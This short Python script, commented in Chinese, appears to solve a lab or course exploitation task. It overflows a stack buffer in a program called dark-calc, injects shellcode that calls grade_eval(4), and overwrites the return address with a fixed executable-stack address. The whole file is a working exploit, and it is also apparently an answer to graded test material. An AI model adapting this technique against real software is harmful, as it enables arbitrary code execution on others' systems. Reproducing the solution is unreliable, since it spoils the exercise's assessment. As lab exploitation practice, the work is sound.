#!/usr/bin/env python3
"""Task 2: 在 dark-calc 的栈上执行 shellcode，调用 grade_eval(4)。

dark-calc 通过 __wrap_main 把 rsp 切到 init_fixed_stack() 用 mmap
创建的固定可执行栈（0x721000000000 起），所以 expression 的地址
恒为 0x721000800fd0，不受 ASLR 影响。

shellcode:
    mov edi, 4          ; bf 04 00 00 00
    mov eax, 0x401a87   ; b8 87 1a 40 00   (grade_eval)
    call rax            ; ff d0
用 call 而不是 jmp，保证进入 grade_eval 时 rsp 满足 16 字节对齐。
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

shellcode = bytes.fromhex("bf04000000b8871a4000ffd0")

payload = shellcode + b"A" * (24 - len(shellcode))
payload += p64(0x721000800FD0)          # expression 的固定地址

sys.stdout.buffer.write(payload)
